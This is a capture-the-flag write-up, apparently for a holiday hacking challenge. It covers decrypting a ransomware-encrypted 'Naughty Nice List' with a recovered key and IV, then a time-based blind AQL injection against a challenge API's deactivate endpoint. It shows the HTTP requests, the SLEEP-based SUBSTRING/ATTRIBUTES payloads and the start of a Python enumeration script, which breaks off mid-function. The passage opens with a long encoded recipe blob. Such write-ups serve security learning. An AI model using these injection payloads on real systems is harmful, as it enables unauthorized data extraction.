J7SltDIBIGU8amrSyTCFIzS5S%2BTtZi2Hohh3Tm9IAmGPdCEFuQpTsUYZXCIG2d9XH6v0SppsBv/VhWMfe03ijHCf7a5gHJFdeqXZw9prz54M7LzWFDQFccgJNUprz3Kaiv2ZiK4Dz05mHxbnjLptv7xbJVheuxtC7CryV/Q4dwBLS0pxWckEm8RKX1qboyU/il1YfZdEva9r8Cc5CVhE28b59pkBs3Rm4IJjJcbwCH2wvyxAjKgXcg9jb/iO/9M7IIcs4Krcx7z1/gcllOImru1EEqAIaMwSrk626YId%2B68Ipb2aLqUeH6kJZZ9M56FOkJ2bJpCdrzERB1HW8tlUXj1G8j7WYkJ12gNULxsLz%2BAZ67pum7bbOFWXnwKQu/0F81XV1LD5gpvbRgXRgZ0f45UxAziFaoq/L5Az2BrQVJYBuG85Dlv4BbYDs84SnwS6gvg/vY0dDgRa91bF9M24o0MitSjOO7E5s%2B8J64lwIf3aadrGmYWK9AskDj8msE6V9NaeLDxedR2e2UZ8fHYJjSqCDc4y5502WCZCpO3n5xBTgtbWxf8sZt4y5xfqjoCZv/ukHSQh8QodUH5xegnuTx0cp5MHOgwq6WWJIpJNPNcZqhR61AeadnVBiimsPtiEykj0XV/xRZdMPNk5DGLZo90MYfAbsuAn%2BeqhYiw70vrwHQoH73hJq1UYfjIkcPArOa5XXQSUL/aLDt6EG2hdqyAkFbeQUQBtLwAO2w9W74D57KLzuIImAsTud3p21CVtsP2qGofYaAeZupIwYaNIQivRpBsOEPNZFyCbwPQQaolCCT%2B9sC9h/qBR7cTT5oPxGFJlcVZ2Fd2WYLI%2BVUid6OKxhhNhsl9VvJd6HcNnPu1a3JET1Rf5643E27HPKS9UqriQQB/hmjkKmADFeuWsOMNGhe8XcuPQvFfrWbFhTSGHiPReSDdcXrAC9cu0CZur5ojtWGmt6ZUjhjcefAGrBFyzqruk01yCmGAgFFvlXf0vUqcPRF222l9PAzh5/zcnsuGOrU4c%2B2UA1/2xaZqYvQMEPLAUFlInRXOCgzF4srHgRFEMPs%2BTJx2hp%2BxkcPWwRdSJhKDIw5YI0dJNVDdNXEz2zasYY2Ng6VhK2fm3UlNoi5jdX7nxlnLIRxZPzZ9d9k7mp5lb5zoKxsya58EZOTks3dWEGKCB9p3Z6r9YM9SujLSUmpeXXC6D8si2Up8cQeH3ftf35L4JYNS%2BkLpToMj01/TiDcZ1z24gAa1wBHmGUVOkWacWoTQVSZqkkSatOULQ88b/mCXdr9wW8qJuPX/6Lgy16yA%2B4YYKKx7FnjcNEtzsOTBwk8z8LUMLtFWhK%2BwdGPph33eDVO6S3b8vMwp%2BlBT7B73oQvR3DMNGIXDR3wPcLKjvHQxs3y3iDj6Z4Hff8TdsGBglPV036BazqpNLJ8qxQe9tz7aqMhYolXiPm8ymNf%2BplTpR6euytKSH7qaPTHICnxEvReLI77zkh4msn54vyg5cfb6eRNqL1aRw4xvLoZe4DLgJDfuVIZBAwmMxJJBCoR%2B30EyiJ60%2BMqFnnfSBPOa%2BmJo5XwTPFKOgtPeJuq77kCO5/V52ANMROaY2c4Ee6EA6Hk8mAaY723QgFP/UMR1EDD%2Bx7WyGk8ZH39RGI4iL%2Begn2meyv2MQSECxcty8R%2BddXKY1/MC7QuUIWnv0wyiwvrpsl/RmXQGq6mzhw7%2BHJ1bbc5CZzaaAgrKYaLf0Uupj%2BeKmfVf%2BAleYLTPqT/1RI2in0FyeMfm8EvDfTNk/r8GrM3ouabxbtgrlyochs0VfCbcHtKLkmhdIg4AR5MK6JFIOMKxy6u9NbkwYH%2BJzJUKZyzh/vFN6lMjAq2eG61enfC1rSA8wix7S5NleSDRZlsd23NC5xD2vx6wzunMPous7qnlp3emifIcI9L1%2BMSmxfBijy/zhxIqDtJmyzPPDgGJ7L2LPKgFviw8r4hBQ35M%2B2BHR4l1VAykmbOAsQZsYj5SGKZtAH%2BfvZlwLPItWDOBSfPcOdyLNSeJiSmigQNqIfYTtId0dncIAJaqbSQoZbRtwxv/czXLCtt01pd5hvmPpaYCxL/6ejkhZpVLUM/w4oJIYumnyuZ8vB08gYswoEWUUSMceMEFrWxwnzCYBLmL5m/VdVjrY/tS1VyrZ7RtdRKeF5ukAdVEidyc/b%2BKQ6rkdbveyWBYyACLZGM/B1fvqLSHBIy87uunVvVn27fYKk9ohjWegBgWxvYtXZZjCkn3Nn1yFIepXiR1RlNIqmjTGi1t8y5UmI9YbcvaPtNnTC24UNdMoTICFVT1LzIMna6PCrod7%2Bbf1NLEUtCY9Fc0Tv960S43ZRMWrMB1HjcquC1HsD%2BCzFeAFI0O3/PJFzggpsPw8VSpvF38s0HBl%2BJRQlwrudkpHgp9QilYByorXsOR1wbf7ZuTibTXATG6knpb2Tyvum5JiXAclBHdCvYFLnfCrtEwUVApXcTOnInvw9/9XSif0HWBUlE94fNvYuUtkQA7pdu3GMTz1PdMjH7Ta6jqyc0pV2sts8CX4CH/vKheWlEmoflkcmG3VyXJGid2QWu8L5ueTp3mixvZFbdHaVGolDH8d7ONPmUc5zopEmTAVWn/OBd2161l8XqhI%2BDuiENJ%2B2yGafWgc3rFxFKW1yCLgVnnd1yJwVG5Ls/ZcMD8kDTeZb58eagwZBLQSqm7Fs7b8aYKYP1SW1SuHF5KiKS7zjtU/xCY41p9k5IKMuZ16Io6ipSctWCpj57ewiBSRA/Ni38usG8oP2wOV1YfReHbaDZgqL4bWsLhe7eMWt0lvcbev8uZ3a%2Beuj/Izs0n8Q47V16saDYp%2Bhhe%2BJlkQ2k/4CLLtMvVFOTaMZcvYKGuXJmV51EfnIRbvORAv6RkFIR9jYn9aaZjZe0ugSuvQadLD5qKzAg3GcwryM5W2guk64t7cz9geYLrOO%2Bu/5hOe/Pdx3%2BnTq4Nk3PxyaNow/zI3szlmdXpkLMPsO8sfz60tm6CqMUf4/6KD3HrZ50LYDfAtb984TsuJiEjcGymbceb82elR6bTFsjS18ChYDNVR8BPOaGdE1H/Qxooivx9Ew1ZC7O8ri/mgewO28%2BxdmIczGs2ncd0/UulNY/YALu7rgdOShlcidf/KNwi%2BWM3%2Bqge1nVsX0mMOb99K1PtCMF2IqTVze0DPOg0nMV8DHjppMJwtVuA2FrdVdF72kqXBQNl0G8tFaaoq%2ByM4%2B7MQt9MogKo88EousFtW1xFXDcvVggb63QyGiu4xO/LSU940cjTBLk7pMRJfybiW3oQen71onSJKuJhXOnqn3MxF29PteRhhnXgdy%2BaSZT5sY1K6cHLYJlRsb/heXi0UiAig0ZZoULAIQUF0ilpYOqGH8jq6uCy48kMUTppYChKlabYarDIiipQwK6/S8VyzS6E2UDU/6sSfcdFGGsWj7uUgzrcG5AAfqBd4RCw2MshXGm/Edf2mbNwKGcvF7U/OefSks3YXBc%2B52bblCKlGLqN7e8EyDrur3bl3cO9FgQt04/2nVCO3IWgbz1zCF1VmzSN9uTBYf6JxGIhloBPne5m5o%2BRMF8MaCBxg9N0wTu%2BEkOwXbsKiZ1QfMmEUIP47an8d/ZaMZ%2BpLmWtXb35cxrROYFcoPXScNBUc4bhLCCo8cArutbFWYaGSlu6SlOewsM5S/xhO1CXY/rqu7HGrn22Pll5n%2BcsxPQa62g5NYtLGnieIBOxjRHwN7EcfsjY8jgCNCbkL%2B2uv5P%2BtqqIhRoxG4SdOmRxCvQZ6GOSlgTuaWWjCk2S6moJSJZwvTIxI5XD70YAR/HietP93tCSSDtOjJexTyBH%2BaixzVUrfXy8Spq4%2BjjHCsLIhtHnt2Y7v8KPUVk6Adlj6TE13EfKRhcJ3d9gF5NpVVyCgvRci1wDXmj3F1Bgo0JHpPJX%2BtKz4Zwu9spnXQdT5AAIqn70V/zHYPb9MG0LzxzXM3Fa9/b4i/peFRFEsmeiF4TUvIDw/7uH10CbuLc7z9FA1IM8sqAnhdYDKlY05q/3djnEOvdgjnSlOOwev1lZ%2BdE4lx710C0WXpdK4qg1QKXjl9j6DqKCKlNsW3BN//Zx1ID8TtecL/RNh9HL4uU04UVoocLZzY98D/yX8r%2Bq3ndN%2BP5crJeBuTVkrivSYGtOCMrOwkxoZKqdjcTRfrdcA1ZoK2N3zMAWIp8pe2SCfx4F/QZ2EHbJZ1aJD9AH%2BhCvtn27KZVLlAjm3vSUBEzKZZ8QgrNaK22fJmnRBdg/QHI7ugXjIpaGltYUvtkBLFqQSwoxshrosSP44kTF6ru%2Bx1Ow1vzEva4qdWBztpaG9w5QBgB02zofGohr5w7zlEBAKJUqoKQkZrt9ftQz5CA97IZzVkKbGiQw%2BuF3H9/c4a2XKUaXtk21hPjBxzLNdNV9NGRLGVgevJlo1sroSLsD%2Bka8Mf8deNOkW8DgvTU4y5hCO/QbGPVx4gRK%2B9y/YVx7n1D%2BV5Ybhm7MP0klyCEMfaQUNB/IcfZjGT0lufxmo7cHs1HbWuSUGXc7XFhDu5/j1%2BP2wGj2OLNldIt8ZNEN6WBIwvzfaMWhp0hWU77YISYjwWiQmsevEEMHdwHVkV6sLoRVDgn5nIzUBelizJsjc6OviAdZNDK65v0C9ETYjZ35tWbOGg8kMlTf0FfVT8t3%2BHAtYywq0coQXxNU6dK4XPQZh9q5AwJHd1YPkURsLU9m1b%2BqhA0hZqovIKnmQQKMcmlfx%2BEmBv9W/qN5t5/3yw70gzq1Tnhwgl38d3t60U5ZtRUqJ%2BJPDeoKb6F9yw283QusfMyJtn7WrutecR2FmMlxR3rpjVh2fuHoaB0kqOqblGLBlqeRQ9cjSr2SmIzB4feqtGBMI/pIsKfZfUNuqPdXe/TgvpT8Ne9bELtVQzoEx2v02Nsk4RucLt4r%2BTsdkNazfNiCXi3aIbLagCr14tQMyGrapEX61nEXg7dezUTnTHIdJMJ%2BzjdxN5OBqC4TBCZBmy9acZAAZWYl%2B40AbK7tV5wk01Kk2KEvkfEZufR6ZCpaEGX3ZnQYCw0hpq79NCbrfG8%2BZRnD1JyEAdA1C35dfdxkJqUNtMISXJHj5QX7xQpcPJxUsNVj%2Bj/fOdApISQr3tagInmhh4eKUfPRqGzBUNNlV%2BOQujhUODPEBo919Da6SWIQ8Gb65HNlUQv5dl2P%2BSHIfmKo0Kk0mbP%2BjTJo277C/9ZxxPU4x3ClaqomH0Ziccn/13bglqk/4saqDgl5oxdM6tvkKOTaYAYzZBtPsZU77RVG4CQt7oRCsk2iadPxtAs8kzzb2d9ieUN0Sz2MGu40X%2BS91FqPfgQOgjsZf0rkbAZoBvS1nejtKcJyf1JXx95ik0kFRnwEIOy4lZKPD7ONYZB1KlqSPE0u0ex47jPAcxU/xTYqrtYe3epyNOQsYAWDlTsd2VeKJM0i03jGYDFAK0ZxSqD79k/Tkn3iysxzeMJlXBc%2BL4Ib95Z%2BeFyBnCq49cBaUIuDSeWafxFj5qxwFgKDxsGK7rUkTTklkaZ%2B29KwXVy6FGjfmiN2E4PxZXf4sSHD70HtokiRqCkrQXFm%2BY%2BLer8F1LTWgVIKepSXHrLC1opdhBqSXE0qni%2B1x1m2BUZ6bc5E9yNHcobWMXK9rG4GwcsYUspoM2InA5vWt0vpdRue7N25T/QFpCJ7GV1W0eRksbjC0lSOJzOWWI0ISKJ74VuTnHACb%2BTKvrflDX67dXFshuJKByLZx6qY1xHLBv9tzmyFAEf1g5qGH4aQcNPsRnw/pSs4Mk/f%2Bz%2BFURBUcVuII%2B3FKbcLg90iig5bPM9wQ8H8WSO5gjUt1YosJBbSDwhCzXzpB1q9MZoArZFLb3UEpG7BY0q/I/%2BZx3yZ5q/RdxFKSQLuWo51g2F0siDyEeuG%2BL8NuGJ56Q2qnDiPtL6rDH78MZGsmVHoD7r3ZmBJ2i9RSiU3zGIzB2HFldNjY62ewPZUNpIiEVoaEM1ZWDmN1hc4C15RWp/YlAkMuv3BlPCMUq10eoIVMD9VHrYSbLCszwpNQe067/bGr3PbZ/VIKt6lCYpv1QewY3SVLdAQiR%2BIzGX56QfAz8h6g/vrx2aJKuGraOhObVyJ%2BrgPC%2BQ7xCDQ9P2K%2B%2B7cJRK7fATkXel2LLLu90os94Cd%2BNRKGJ07E5gp8vWB1c4v9OZIT0m0/eiDk6QtpdNcwMOAV59XUknUl7E/zWperz54kva%2Bu3xRrIcLr9arC3bLpOBJmmYddC4gwGgEgPCh2AQBltDCn2byxwaJz3GpD5tYhEjP8/4gxWyw4AXyGBBi4r9b2oNDZXBauum/JDR4WD5PJHc3qAllC7xUw7qgXehlY/OeRUjKNmFQoR%2BsnQKfwC%2BXJcwfs76j5j5rtKel04gjYkW2WAC5BydPmp2lKqQjMVC7bJy8j1hDToqyeiVDw5GvBuF%2B4nFRtR%2BIAMTi9AmJkgUbZtjcmqT2sDDMcmmJc7TdZcXeHEbQAoT0gAmmUupX4Ut3/98/oYfqATerkC9vhWFUyBbX4ucZQ79c52fPMevO7lrAzM5qmbEF7v2rWdmuXX8aRRQRnw3wr8oZVnxIT730CYajptA2qXY2inABrcMzyqG263ByO%2BZ/XG9CfJ0g%2BBeLJoiQrUFKY7sNLzVDhKnPTYtUN4MF7C5LfdEzzmQiYcJuudt%2Ba8U5uWZdZ%2BSp0bEJfAV1I889HG6x%2Be8riulQFnJWdpkmIP2Eptloznix0/YQoCwn11yfaW537YEI7zIrcpb3lgyK/A0f%2Bzzcu9Qib0xB4w40CQlX1q%2BkNJ2urb%2BMl2piOZlatbXq9qrufRId7WAmGV7cim0ZbCxpW5OfvJEbrSdsl%2BGbxczw0u2i8F74Hkh/83j4tWAcb/2L3JwYTW8W0nqatcvpW2vFWjPA1lhb9fORQLjW53J6R/OIdqTCXXz4QFqb6dR/PyHda4B61d5P5Sajw4xMUeK%2BD7VPpJ3DDcwCBDXiwUEJaFmB%2BLAhqnEoj6cmE/3FIiy5lI0%2BzF0W%2BkUyg3k9eN5xbgNQPE3Avybao3usDhuwr36/rS8iY7YeRIg0WaaRu9S1zWmMAJOPzmSIQUCaZOgjn76Rb8WN6QYOTq2nLFQvGlwdmuwy9t6myqSj24SlM6jLnGKnUEOrNUfso9UJoCaQmnuwHen7ZOobVIQEIMSPju%2BH/7sqHv6rIQKyNoN%2BCkmCmedMj4E9ZPKW/U2x2fyLifM9p3e%2BHbpu80uWmTgfJDqpPSssDV8xB0R5N0BeX3CZh/Ngk0c3oAGIeujQtlOtrRATXyZVbKI52cbJb6SzYwlsBI8cVGcr7Drb4iNAPlWSrjj/yUoM4ja%2B3%2BfO5WH15g6KYnTgMUvUEhF1gqI1%2BUSltrZNU2n4n6qJ9tB%2BSM8cJ56UMPfjzKnf6PvBJR1FVxDoXDOfThHHiqvs0NvhsIMTtIjfMu0hmyjm0iy937agMhuwcHP5YPpa%2BXof/wwlQLjhD0TIVf9cmlqbXswE4lqFpOk3obXMvQgvwWvdnCojk8ZYT9woUaU8CkHYu9FpVl1l/QZsEeNir7bVciKEotlLlmucwNcXqI32YqZi6m4K2VhReWvp4SCzNkelC42y1NK1IREXjL4ahFxT4cj6IeN5LjZ0EldmsO5uL8o3Ak9pRMpqoud/VceBPbYE5u/qXLN3/R%2B15hIF9Dqfdn3lV2hdFOSyCqaANhGMuOHNehqwna/qhYw6HFGohDCrpsOg5aQxJRjpT7BY9KAkyEVXGW3S8g3Zn%2BTtkUdffIbwROO84CxKRCKhBgY8n2Do8i/QPv02ohor/tYv00/dKElqQlkMDppFLV34kvNQfsZsAPxUZw%2ByAHLgC3SdqfzeIiXYboKKW1KpJm34dq5b6oLjC5vmafHyoK5U28DH/bOoQQV4sVN48uNfO/7k9nFE/2Hc0WNCen5kVusFxlN9sj0CCV22rXkWcYpfKfNYwGbEd4b1gGopFm3w52dClYSEMZgGmdj5kTUqlClf/295EN3XticzCc/lW0kX6FxtVdvRVXQNW4v4whWvXJbli7pfHZ0KRs90PHUFgbtsj1elFwpoDbhoF840a53PPLtNdJErnZ4KeeREwYOkvoioseoGLDDbXEAryx5RmhNUl3besU0332yW0p1huiHxh3KeKfTO/Pq7eHEKnhClGVaz6MgXAjCtWiTVnoMCZ1QGlfnWVdMWE1kE2inx1q8V0231VSYg9CHxaB6MJlVOa4wKQ1ZdnW1PKecoguYul0H9tOhxxedAZnNuZdDOTmFqqpBr4Zt%2BGj7BJTMLpWKRuz6trPs3GIG6FWoAwXnK1thZCu%2Bix8fRNmHFblNF2by7yqfdkzh5Ys0nR8cQHVRk1EIbaBUbV/hFfkjf92N7/XrgtKLq2N9Gz50U2zea/zEvNpoa7HayHca8PpET7qrE32tf9Sr%2BnqW4GNvmm5Kp%2B/A/hrJKGBBcTVQjYQhDhHo2BDOwGjIzO/A74cVIVqpoEO3v8tePnElfgG/TBNLh/Lg24qoE5y8fkVhVQPovIbXYVJjhAGxYrTiTHw%2BOyaG4JxrjewdMOt1Ar7goABTQ1s9rJJ8QwtiCZnS6C0aObp%2BQM839M1FLjo1Ow7XZWBK8NSIBRaK8PSO6fbgKXARs%2B4mB0FvHLsxZawBtbG3ikXOMvYoA0d9bJLxIGjtm2FjKIT05ZPMOCfSDwRn15cNU4/qW0NgPV15UJUNcKL2Xhvx/sSAOEC1N/j/tjN8cwEUanGIJ985bfoB1QvVuqMpAYeK%2BvzM/vEYhvJk7XeycC0Wr2D1vAy9wpSOZERm1qz3WK7obm71uSD4Fcibg74hA1IOeDj2NjOdnola0ZVKcb75qA4neV35njtFnzKgamd4WHIXKnu5SiMPj48RcsoesxyJ3itMVayJKbCfekqNBikbeBFH1WJ41AEzHY1YrrLen1yxxjd4H4EIHp5lvWRN5IbmNEMKK4irAow9ePIj/2cN2mJOjxFo9CXYXtPgBVKcQiTYfAE6t3gtRjGfJoc5Pq3azgMmneWKSNl0Pc4DM4IQurfdAE9DClIRu21XpmNS9cozbTnuY2TM1K71j9TEG4/v1r2A5I5TonWMuGxLxBRgTuO4PG8JC9/pc57ncgRX7HSNjt0DdFQhsNPmgxucwBvMySlcor%2Bfavt9wk4lsQxnIKGwgPE%2B5JLdKHcCLU//ksHJy/82qZuYyo1itncZFPHSNAf5Sc139hASS/ShhasBPVILmz1YnLYK6sP%2B59af28zK4v5y%2BH4PEX478%2BTI7ntOfgr%2BNvh877nxoRD0S8m0tzbTBUc/cn5dU%2B7DUCIYfolpg4XaJf0hSWBnWnpGy9rrqd12EcpqKhdn2OSYjDyuKcTjaMRNO0iknm64Xbak%2BQnywTHroQRS8eeXXs7CcBB0%2Brj7l5sFz5%2BK0XYiRy%2BweeyzmTZYPqwav1gulcPk0YFcmok1YzXlYqX6RbzxBPVIT/RJfpwaqJqMTtXzFXxXpKnW4TFFD7Nh%2B6OXnBl0aCf6u%2BEDcv/cq%2BtrGP%2B7rr0ARG%2BI6rjLpJSCm2JSUMEgyBcCi1FgmCtXUyKAbha016hhHdr6SICUfeMCFhN96tbBgb4dHHDPyHK7kUnSBg9TpVJHY7hm%2ByFano4Tbcshale0e/heVgY9Ny%2B/mKZ5mb7T44xnKd2VPothR1nGFb5sKdBjpn33KCfcQHNbHaOwt0OOeC/09UGLNSph0maVr%2BfL0qKMvT4Vuqshm4KBe%2Bq3VeZK/MJhl%2BoxJOrjOoz2CtUQfbooCInt7iCKR/lG8OKF5ekgNbCG4Taq6RfYcXSZYYeBxOZIkIa1ycV/pOszvJt9JITckd2pn5G2MGp2G2tdbQ%2Bxl%2BSTbrmHNbNsK2HiLk9ZukaLmbeKyRniq2Ihc0RTvagD3bGJE2RABLPIUP9H3axUDxYmnWpe4rb5u/t6UpNX2FBB4Q7FXvTTO%2BW9xNdlLqud/jyvzyFCU2eIxvDWI2x%2BWQa5D4xCkMBydYU9YYwqFVgW5OjcvMyvBUkJhS5NS/oSjJbRJS6JpmVZTgEftPRLk42AaKGc3RC/padzMXyNBD0YLBWuBunx2wwD0S9W3HYR3GDlum/XOYyPDNej99ZvIXAu8mJtHmkZjvr8DJpxP%2Bgb8IDQqflfXeuL4i3cAv9QtvrPBOHg%2BQ01ZQopDoIoIhQXYzG6FvCFn2TT14xOpBqMXAo/L3XsheQLii4g2bt29XqlplRFoPmxNY%2BXGly0Wdh%2BI/Foi8NdPOwNk9jXa5GhhBFGfo3C1O35LNpldqr9diQqXnV%2Ba8qGjcd/b6/zDaNADdEkbWKL1fg">another CyberChef recipe</a>, use the private key and IV to decrypt the Naughty Nice List - the `naughty_nice_list.csv.frostbit` file provided in the intial artifacts.  Specify the key and IV as `e5c6556e8aa963063c33e7af1c9650e` and `510f1ccb54b9cbc7` respectively, a mode of **CBC/NoPadding**, and both an Input and Output of **Raw**.  For the input, use the **Open File as Input** button, and navigate to the encrypted CSV file.  Once the file loads, the recipe should automatically apply, and the decrypted contents of the file should display!

Scroll down to the very bottom of the file, to display the 440th person on the Naughty Nice List, as requested within the Objective question.

![](/content/images/2024/12/image-27.png)

GLORRYYYYYYY!

Answer: `Xena Xtreme`

### Objective Takeaways {#objective-takeaways-2}

The Decrypting the Naughty Nice List objective was a big challenge!  We had to analyze the ransomware artifacts to understand it's functionality.  Once discovering the ransomware note, we were able to analyze the website hosting the note, and discover a few vulnerabilities with the web application.  There were some publicly available artifacts, which allowed us to understand how the ransomeware both "encrypted" files, and validated local files on the server.  We identified a directory traversal vulnerability, and abused the hashing functions to extract the private key used to encrypt the Naughty Nice list.

## Objective: Deactivate Frostbit Naughty-Nice List Publication {#objective-deactivate-frostbit-naughty-nice-list-publication}

> This objective was completed by the author after completing the Decrypt objective.  Therefore, there will be references to information and enumeration steps from the previous objective.  It was not required to complete the Decrypt challenge in order to solve Deactivate.  However, if doing Deactivate first, there may be additional enumeration steps needed to proceed within the challenge.  These steps can be found within the Decrypt objective.

The objective states:

**Wombley's ransomware server is threatening to publish the Naughty-Nice list. Find a way to deactivate the publication of the Naughty-Nice list by the ransomware server.**

We'll use the same artifacts generated by the Decrypt objective we've just completed.

### Prior Challenge Hints {#prior-challenge-hints}

Within the SantaVision challenge, another one of the MQTT messages within the `frostbitfeed` appeared to be the syntax needed to deactivate the ransomware.

![](/content/images/2025/01/image.png)

### Debug to Identify a Database {#debug-to-identify-a-database}

It provides the URI.  Attempting to use the URI, using a Proxy such as Burp, returns an `Invalid Request` error message.

![](/content/images/2025/01/image-2.png)

Attempting to fuzz the request further, by adding an `X-Api-Key` header with a common SQL injection value, and adding the `debug=true` (found from the previous objective), returned a specific error.

```http
GET /api/v1/frostbitadmin/bot/f15b11de-c727-4d70-b68c-d300b37e0150/deactivate?debug=true HTTP/2
Host: api.frostbit.app
User-Agent: Go-http-client/1.1
X-Api-Key: %20or%20'a'%3d'a'
Content-Type: application/json
Accept-Encoding: gzip
```

The error message, which appears to be an [ArangoDB](https://docs.arangodb.com/3.11/about-arangodb/) error message.

```json
{"debug":true,"error":"Timeout or error in query:\nFOR doc IN config\n    FILTER doc.<key_name_omitted> == '{user_supplied_x_api_key}'\n    <other_query_lines_omitted>\n    RETURN doc"}
```

The error message indicates:

<ul><li>The server takes the user supplied <code>X-Api-Key</code> value, and uses it in an ArangoDB lookup</li><li>We do not know the name of the column, the query is filtered using, as it is redacted within the error.</li><li>The query looks at the <code>config</code> collection of documents.</li><li>We do not know if there are any additional columns or filters used within the query</li></ul>

### Enumerating User Input Filtering {#enumerating-user-input-filtering}

The server appears to be filtering the user input prior to processing the request.  Various error messages indicated filtering of some special characters, as well as [certain ArangoDB keywords](https://docs.arangodb.com/3.10/aql/fundamentals/syntax/#:~:text=The%20complete%20list%20of%20keywords%20is%20currently).  Testing was completed by using Burp Intruder to append the ArangoDB keyword to the previous GET request.  The following keywords were identified as *<u>invalid</u>*:

<ul><li><code>FOR</code></li><li><code>RETURN</code></li><li><code>FILTER</code></li><li><code>INSERT</code></li><li><code>UPDATE</code></li><li><code>WITH</code></li></ul>

So we will need to use a SQL Injection which does **NOT** include these keywords.

### METHOD Not Allowed {#method-not-allowed}

The `/deactivate` URI was enumerated for all of the possible [HTTP Methods/Verbs](https://developer.mozilla.org/en-US/docs/Web/HTTP/Methods) that the server might allow.  It appears to block all methods except for `GET`.

### Analyzing a Path Forward {#analyzing-a-path-forward}

The error message indicates:

<ul><li>The server takes the user supplied <code>X-Api-Key</code> value, and uses it in an ArangoDB lookup.</li><li>We do not know the name of the column, the query is filtered using, as it is redacted within the error.</li><li>The query looks at the <code>config</code> collection of <a href="https://docs.arangodb.com/3.10/concepts/data-models/#document-model">documents</a>.</li><li>We do not know if there are any additional columns or filters used within the query, as other lines within the query were emitted.</li></ul>

The path forward would appear to be finding a way to enumerate first the key names of the JSON object within the `config` doucment, and then subsequently use those columns to enumerate for the `X-Api-Key` value.

### Logic for Enumerating the Database {#logic-for-enumerating-the-database}

Understanding what keywords, and certain special characters which are blocked, we can begin to refine our methods used to enumerate the database.  A common SQLi practice is to chain multiple logical - or in our DB-specific case  `FILTER` conditions together, using single- or double-quotes to close the pre-defined filter.  The generic syntax we will use is `' OR A==A AND B==B AND '1=='1`, for the following reasons:

<ul><li><code>'</code> - First single quote is used to close the currently unknown <code>X-Api-Key</code> document key</li><li><code>OR</code> - A logical <code>OR</code> statement, since the remainder of the logic are a sequence of <code>AND</code> statements, each of those values must be <code>true</code> in order for the entire <code>FILTER</code> statement to be valid.</li><li><code>A==A AND B==B</code> - Two separate conditions, both which will need to be true.  We will use two separate values/need two conditions, which will be explained shortly.</li><li><code>'1'=='1</code> - The values inside the quotes are less relevant, so much as they match.  The closing quote is missing from the second <code>1</code> value intentionally, as we will use the close quote that's in the pre-defined query.  During testing for user input, it was determined that <a href="https://docs.arangodb.com/3.10/aql/fundamentals/syntax/#comments">ArangoDB comments</a> were filtered, and not allowed to be passed to the server.</li></ul>

### Power Napping FTW {#power-napping-ftw}

Using some of that logic, we can test to see if the database will process a `SLEEP` command - a common technique used in [blind-based SQLi](https://owasp.org/www-community/attacks/Blind_SQL_Injection#time-based).  Sure enough, adding the command delays the return time for the server response.

Comparing the server response time in the bottom right-hand corner of a SQL injection request without `SLEEP` included:

![](/content/images/2025/01/image-8.png)

To a request with `SLEEP(2)`:

![](/content/images/2025/01/image-7.png)

### Further Refining our AQL Queries {#further-refining-our-aql-queries}

We have a path forward to enumerate the database document key names, and eventually the values of those keys using a timing-based SQL Injection attack.  However, prior to proceeding, we must further refine the ArangoDB syntax used within our `FILTER` logic.

There are many [AQL String functions](https://docs.arangodb.com/3.10/aql/functions/string/) available to enumerate the key values.  We will assume we would want to enumerate all upper- and lower-case ASCII characters, numbers, and special characters.  The special characters included were not filtered in our testing, and may be common space delimeters for key names.

Two likely string function candidates are the  [`LIKE` function](https://docs.arangodb.com/3.10/aql/functions/string/#like) and [`SUBSTRING` function](https://docs.arangodb.com/3.10/aql/functions/string/#substring).  However, further analysis of the AQL Documentation reveals that the `LIKE` String function [treats underscore as wildcard values](https://docs.arangodb.com/3.10/aql/functions/string/#like:~:text=using%20wildcard%20matching,single%20arbitrary%20character).  Sure, the value could be escaped using some additional logic in our eventual code, but that's more tedious than necessary.  Instead we'll proceed with enumerating the database using the `SUBSTRING` function.

Additionally, key values can be enumerated using the `ATTRIBUTES()` [document function](https://docs.arangodb.com/3.11/aql/functions/document-object/#attributes), which returns an array of the keys.

To enumerate the keys, the logic used will be:

```text
' OR SUBSTRING(ATTRIBUTES(doc)[<attribute_index>], <position>, 1) == '<character>` AND sleep(1) AND '1'=='1
```
{: data-label="AQL" }

<ul><li><code>ATTRIBUTES(doc)[&lt;attribute_index&gt;]</code> - iterates though each of the keys in the <code>doc</code> document, the name of which we retrieved from a previous server error message.</li><li><code>SUBSTRING(..., &lt;position&gt;, 1) == &lt;character&gt;'</code> - Takes the specific key retrieved from the previous function, and uses the <code>SUBSTRING</code> function to check if the N<em>th </em>value - represented as <code>&lt;position&gt;</code>, matches the character value of <code>&lt;character&gt;</code>.  </li><li><code>AND sleep(1) AND '1'=='1</code> - follows the same logic as our previous commands, shortening the sleep time, to speed up the query we reduce the sleep time from 2 seconds to 1 second.  If the previous <code>ATTRIBUTES()</code> function returns as <code>true</code>, the sleep will trigger.</li></ul>

To enumerate the string values of those attributes/keys, the logic will be slightly different.

```text
' OR SUBSTRING(doc.<attribute>, <position>, 1) == '<character>' AND sleep(1) AND '1'=='1
```
{: data-label="AQL" }

<ul><li><code>SUBSTRING(doc.&lt;attribute&gt;, &lt;position&gt;,1) == '&lt;character&gt;'</code> - similar to the previous <code>SUBSTRING</code> logic, but instead of iterating through the keys, we iterate through each character of each attribute/key, and find the appropriate <code>&lt;character&gt;</code>.</li><li><code>AND sleep(1) AND '1'=='1</code> - this portion of the logic is identical to the previous.</li></ul>

### Scripting a Solution {#scripting-a-solution}

To script a solution we'll use the various payloads with some additional logic.  As a refresher, we'll:

<ul><li>Be enumerating all allowed special characters, numbers, and  lower- and upper-case ASCII characters.</li><li>Issue a <code>GET</code> request with the payload, and assess the time it takes for the server to respond.  If greater than 2 seconds, the condition is true.  We used 2 seconds as 1 second could lead to some false positives - normal responses could take anywhere from 150 to 1400 milliseconds.  </li><li>Firstly, enumerate the names of the keys/attributes within the <code>doc</code> document.</li><li>After the keys are collected, iterate through each key, and attempting to enumerate each key's value. We skip trying to find the value for any key which begins with an underscore. As we've previously mentioned from the documentation, this tyhpe of key indicates a system attribute, and we assume that won't help us with deactivating the solution.</li></ul>

The solution code looks as such:

```python
import requests
import time
import string
import urllib3

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Target server and proxy configuration
target_url = "https://api.frostbit.app/api/v1/frostbitadmin/bot/e542cd81-fa30-4d32-8603-7a15a7003b89/deactivate"
proxy = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080"
}

# Characters to test (lowercase, uppercase, digits, symbols)
charset = string.ascii_lowercase + string.ascii_uppercase + string.digits + "_-{}[].,:\"' "

# Function to test a specific condition with timing-based delays
def test_condition(payload):
    headers = {
        "X-API-Key": payload,
        "User-Agent": "Go-http-client/1.1",
        "Accept-Encoding": "gzip"
    }

    start_time = time.time()
